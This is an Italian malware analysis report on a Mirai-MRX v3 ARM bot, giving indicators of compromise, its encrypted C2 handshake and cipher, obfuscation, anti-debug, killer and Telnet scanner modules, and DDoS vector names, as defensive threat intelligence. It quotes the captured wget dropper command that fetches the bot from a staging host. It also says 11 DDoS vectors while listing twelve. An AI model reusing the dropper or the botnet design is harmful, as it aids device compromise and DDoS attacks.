# 13 — Mirai-MRX v3 ARM7 Bot (`.zkd` — `204.10.161[.]68:8443`)

## Sommario
Botnet **Mirai-MRX v3** (`1e8f80b3d7392e35_zkd_arm7.elf`, `656.764 B`), compilata **non strippata** con `GCC (Ubuntu 11.4.0-1ubuntu1~22.04.3)` e linkata staticamente con `glibc`. Catturata via Telnet (`wget -q -T 20 -t 1 -O /dev/shm/.zkd http://204.10.161[.]68/bot.arm7`, con fallback `/tmp/.zkd` e `/var/tmp/.zkd`) il `2026-12-06T00:42:50 UTC`.

## Indicatori (IoC)
- **SHA-256**: `1e8f80b3d7392e3565f40f3bc92503b106cb11a60f6f26d921b4d46ac50c0d04`
- **Architettura**: ELF 32-bit LSB ARM EABI5, statico, **not stripped** (`BuildID a8a8a34a0a63612e3885461d57545dbab6b05046`)
- **Staging & C2**: `204.10.161[.]68` — HTTP staging `/bot.arm7`, C2 TCP porta **`8443`** (`srv_addr._2_2_ = 0xfb20` in `resolve_cnc_addr`, big-endian `0x20fb = 8443`)

## Reverse Engineering Statico (`Ghidra 11.4.3`, `1.017` funzioni)
Decompilato completo in `decompiled/1e8f80b3d7392e35_zkd_arm7.c` (`87.443` righe). Essendo il binario non strippato, sono stati estratti tutti i simboli originali:

### 1. Protocollo C2 cifrato `MRX3`
- **`mrx_build_handshake` (`0x1bfc4`)**: costruisce il pacchetto di handshake con magic **`0x3358524d`** (ASCII `"MRX3"`) + versione `0x0403` + checksum FNV-like (`* 0x1b3`).
- **`mrx_rng_init` (`0x1bcf0`) & `mrx_crypt` (`0x1be84`)**: stream cipher custom basato su PRNG Xorshift128 inizializzato con costanti `0x9e3779b9`, `0x243f6a88`, `0x27d4eb2f`, `0xc2b2ae35` e primo FNV `0x1000193`.
- **`send_frame` (`0x11164`)**: incapsula ogni messaggio con header a 6 byte (`tx_seq` uint32 + `len` uint16) cifrato via `mrx_crypt` quando `crypto_ready != 0`.

### 2. Moduli Mirai integrati
- **Offuscamento stringhe**: `table_init` (`0x1ad48`) + `toggle_obf` (`0x1acb8`) con XOR a 4 byte su `table_key`.
- **Anti-debug & single-instance**: `anti_gdb_entry` (`0x110e0`), `ensure_single_instance` (`0x1124c`).
- **Killer & Scanner**: `killer_init` (`0x18188`), `killer_kill_by_port` (`0x17bf4`), `scanner_init` (`0x193b0`, `6.388 B` di codice brute-force Telnet).
- **11 Vettori DDoS**: `attack_app_http`, `attack_app_cfnull`, `attack_app_proxy`, `attack_tcp_syn`, `attack_tcp_ack`, `attack_tcp_stomp`, `attack_udp_generic`, `attack_udp_vse`, `attack_udp_dns`, `attack_udp_plain`, `attack_gre_ip`, `attack_gre_eth`.
